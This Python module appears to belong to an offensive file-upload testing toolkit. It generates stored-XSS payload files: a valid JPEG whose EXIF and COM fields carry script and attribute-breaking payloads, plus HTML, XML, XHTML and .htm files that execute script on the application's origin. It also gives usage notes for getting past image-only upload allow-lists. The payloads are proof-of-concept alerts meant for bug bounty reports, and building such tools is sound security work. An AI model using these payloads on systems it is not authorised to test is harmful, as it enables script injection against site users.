"""Stored XSS carried by files a "images only" upload will happily accept.

Two sinks that keep paying out in bug bounty:

* **Image metadata.** The file is a byte-for-byte valid JPEG; the payload sits
  in EXIF/COM fields. Any page that prints "Artist" or "Description" next to
  the picture executes it.
* **Markup files.** ``.html`` and ``.xml`` are regularly on the allow-list of
  document uploads, and serving them from the application's own origin turns a
  file upload into same-origin script execution.

The payloads are the usual non-destructive proof (``alert(document.domain)``
plus a marker), which is what a report wants.

Reference: CWE-79, and the "Limited File Uploads" section of the HTB File
Upload Attacks module.
"""
from __future__ import annotations

import struct

from ..core import register, Context, Artifact

MARKER = "upload-arsenal-xss"
DEFAULT_PAYLOAD = "<script>alert(document.domain)</script>"
ATTR_PAYLOAD = '"><img src=1 onerror=alert(document.domain)>'


# --------------------------------------------------------------------------- #
# Minimal JPEG with real EXIF tags
# --------------------------------------------------------------------------- #
_SOI = b"\xff\xd8"
_JFIF = b"\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00"
# 1x1 grey JPEG scan data, enough for decoders that insist on real image data.
# Minimal but structurally valid JPEG innards (DQT + SOF0 1x1 + empty scan).
_BODY = (
    b"\xff\xdb\x00C\x00" + bytes([16] * 64)
    + b"\xff\xc0\x00\x0b\x08\x00\x01\x00\x01\x01\x01\x11\x00"
    + b"\xff\xc4\x00\x14\x00\x01" + b"\x00" * 15
    + b"\xff\xda\x00\x08\x01\x01\x00\x00?\x00\xd2\xcf "
)
_EOI = b"\xff\xd9"

# IFD0 ASCII tags that image viewers and galleries commonly print.
_TAG_IMAGE_DESCRIPTION = 0x010E
_TAG_ARTIST = 0x013B
_TAG_COPYRIGHT = 0x8298


def _exif_app1(fields: list[tuple[int, str]]) -> bytes:
    """Build an APP1/Exif segment holding ASCII IFD0 tags."""
    count = len(fields)
    # TIFF header (little endian) + IFD offset 8.
    header = b"II\x2a\x00" + struct.pack("<I", 8)
    entries = b""
    # Data area starts after: IFD count (2) + entries (12 each) + next-IFD (4).
    data_offset = 8 + 2 + count * 12 + 4
    blob = b""
    for tag, text in fields:
        raw = text.encode("utf-8", "replace") + b"\x00"
        if len(raw) <= 4:
            value = raw.ljust(4, b"\x00")
        else:
            value = struct.pack("<I", data_offset + len(blob))
            blob += raw
        entries += struct.pack("<HHI", tag, 2, len(raw)) + value
    tiff = header + struct.pack("<H", count) + entries + struct.pack("<I", 0) + blob
    payload = b"Exif\x00\x00" + tiff
    return b"\xff\xe1" + struct.pack(">H", len(payload) + 2) + payload


def _com(text: str) -> bytes:
    raw = text.encode("utf-8", "replace")
    return b"\xff\xfe" + struct.pack(">H", len(raw) + 2) + raw


def jpeg_with_metadata(payload: str) -> bytes:
    """Valid JPEG whose EXIF + COM fields carry the payload."""
    app1 = _exif_app1([
        (_TAG_IMAGE_DESCRIPTION, payload),
        (_TAG_ARTIST, payload),
        (_TAG_COPYRIGHT, f"{MARKER} {payload}"),
    ])
    return _SOI + _JFIF + app1 + _com(payload) + _BODY + _EOI


# --------------------------------------------------------------------------- #
# Markup files
# --------------------------------------------------------------------------- #
def _html_doc(payload: str) -> str:
    return (
        "<!doctype html>\n<html><head><meta charset=\"utf-8\">\n"
        f"<title>{MARKER}</title></head>\n<body>\n"
        f"<!-- {MARKER}: served from the application's own origin -->\n"
        f"{payload}\n"
        "<script>document.title=document.domain;</script>\n"
        "</body></html>\n"
    )


def _xml_doc(payload: str) -> str:
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<?xml-stylesheet type="text/xsl" href="#stylesheet"?>\n'
        f"<!-- {MARKER} -->\n"
        '<root xmlns:html="http://www.w3.org/1999/xhtml">\n'
        f"  <note>{MARKER}</note>\n"
        "  <html:script>alert(document.domain)</html:script>\n"
        f"  <reflected>{payload}</reflected>\n"
        "</root>\n"
    )


def _xhtml_doc() -> str:
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<html xmlns="http://www.w3.org/1999/xhtml">\n'
        f"<head><title>{MARKER}</title></head>\n"
        "<body><script>alert(document.domain)</script></body>\n"
        "</html>\n"
    )


# --------------------------------------------------------------------------- #
# Techniques
# --------------------------------------------------------------------------- #
@register("metadata-xss", category="stored-xss", risk="safe",
          description="Valid JPEG with XSS in EXIF Artist/Description/COM.",
          reference="CWE-79")
def metadata_xss(ctx: Context):
    for name, payload, desc in [
        ("exif_script.jpg", DEFAULT_PAYLOAD,
         "Script tag in EXIF Description/Artist/Copyright and the COM segment."),
        ("exif_attribute.jpg", ATTR_PAYLOAD,
         "Attribute-breaking payload, for metadata printed inside an attribute."),
    ]:
        yield Artifact(
            relpath=f"stored-xss/{name}", data=jpeg_with_metadata(payload),
            technique="metadata-xss", category="stored-xss", risk="safe",
            description=desc,
            usage="Upload where the gallery shows image metadata. Check the page "
                  "that lists Artist/Description. Serving it as text/html fires "
                  "it even when the metadata is not printed.",
            reference="CWE-79",
        )


@register("markup-upload", category="stored-xss", risk="safe",
          description="HTML/XML/XHTML documents that execute script on the app origin.",
          reference="CWE-79")
def markup_upload(ctx: Context):
    for name, body, desc in [
        ("stored.html", _html_doc(DEFAULT_PAYLOAD),
         "HTML document; same-origin script when served back."),
        ("stored.xml", _xml_doc(DEFAULT_PAYLOAD),
         "XML with an XHTML script node; fires in browsers that render it."),
        ("stored.xhtml", _xhtml_doc(),
         "XHTML served as application/xhtml+xml."),
        ("stored.htm", _html_doc(DEFAULT_PAYLOAD),
         ".htm variant for allow-lists that only list one of the two."),
    ]:
        yield Artifact(
            relpath=f"stored-xss/{name}", data=body,
            technique="markup-upload", category="stored-xss", risk="safe",
            description=desc,
            usage="Upload, then open the stored file directly. It only counts "
                  "when it is served from the application's origin, not from a "
                  "sandboxed download domain.",
            reference="CWE-79",
        )
